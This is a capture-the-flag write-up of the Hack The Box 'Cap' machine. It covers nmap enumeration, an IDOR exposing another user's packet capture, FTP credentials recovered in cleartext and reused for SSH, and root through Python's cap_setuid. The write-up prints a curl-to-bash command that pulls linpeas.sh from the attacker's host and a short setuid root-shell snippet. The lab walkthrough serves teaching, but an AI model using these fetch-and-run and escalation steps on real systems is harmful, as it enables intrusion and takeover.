---
layout: writeup
title: "Cap Writeup - HTB"
description: "IDOR to plaintext credentials, Linux capability privesc. Easy HTB box."
topics:
  - Security
  - CTF
  - Linux
difficulty: beginner
featured: false
last_updated: 2025-09-10
---


From HTB's Machine Info, Cap is easy difficulty and is a Linux box. It has an HTTP server that allows you to perform administrative tasks such as network captures. There are no proper controls to prevent viewing another user's network capture (Insecure Direct Object Reference). The capture contains plaintext credentials that you can use to get some kind of foothold. Then you can use some Linux capability to get root.

## Enumeration

We start the enumeration phase by performing a very extensive `nmap` scan.

```bash
nmap -sCV -A -p- -T4 10.10.10.245
```

![Nmap scan results showing open ports 21 (FTP), 22 (SSH), and 80 (HTTP) on the target machine](/assets/cap/scan.png){:loading="lazy"}

There are 3 ports open here, and 3 key services listening on them. Perhaps we can take something interesting from one of them.

### FTP

![FTP connection attempt showing login failure, indicating anonymous login is disabled](/assets/cap/ftp.png){:loading="lazy"}

As login fails we can conclude that anonymous login is disabled.

### HTTP

Visiting `10.10.10.245` shows us a dashboard, and we can also view the results of the `ip` and `netstat` commands at `/ip` and `/netstat`, respectively. This seems to be an interesting vulnerability.

![Web dashboard interface showing network security monitoring panel with various metrics](/assets/cap/dashboard.png){:loading="lazy"}

![Netstat output page displaying active network connections and listening ports](/assets/cap/netstat.png){:loading="lazy"}

Looking at `http://10.10.10.245/data/2`, we can see that there's a very obvious IDOR vulnerability. If we try to access `/0` we are actually able to download data belonging to another user.

![IDOR vulnerability exploitation accessing data endpoint 0 showing downloadable pcap file](/assets/cap/data_0.png){:loading="lazy"}

This gives us the file `0.pcap`. So a packet capture file that we can analyze with Wireshark.

## Foothold

![Wireshark packet analysis revealing FTP credentials in cleartext: username nathan and password](/assets/cap/wireshark.png){:loading="lazy"}

There was some unencrypted traffic that contained the `FTP` credentials `nathan Buck3tH4TF0RM3!`. Using those, we can log into the `FTP` server and get the following flag:

![FTP session with nathan credentials showing user.txt flag file in home directory](/assets/cap/ftp_file.png){:loading="lazy"}

We can try to use the same credentials with `SSH` as this is a common mispractice:

![Successful SSH login as nathan user using the same credentials found in FTP traffic](/assets/cap/ssh.png){:loading="lazy"}

Bingo, we are inside the host.

## Privilege Escalation

Once inside, let's run the `linpeas.sh` script to look for possible privilege escalation vectors.

To do this, we first need to start up an HTTP server on the same location that our script is, using `sudo python3 -m http.server 80`

Then on the target machine we simply run `curl http://10.10.14.50/linpeas.sh | bash` (assuming 10.10.14.50 is our HTB VPN IP)

![Linpeas output highlighting cap_setuid capability on Python 3.8 binary as privilege escalation vector](/assets/cap/linpeas.png){:loading="lazy"}

Looking at just orange and red alerts (95% of vectors) it's vulnerable to CVE-2021-3560 and /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip.

Looking at these two vulnerabilities, it seems to me that the one with Python is much easier to exploit. From what I can tell, `cap_setuid` allows a process to gain setuid privileges. So, perhaps, we can switch the uid of the process to 0 (root uid).

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

Executing this commands on python3.8 will have this effect:

![Terminal showing successful privilege escalation to root user via Python cap_setuid exploit](/assets/cap/root.png){:loading="lazy"}

We have gained root access and found both flags.
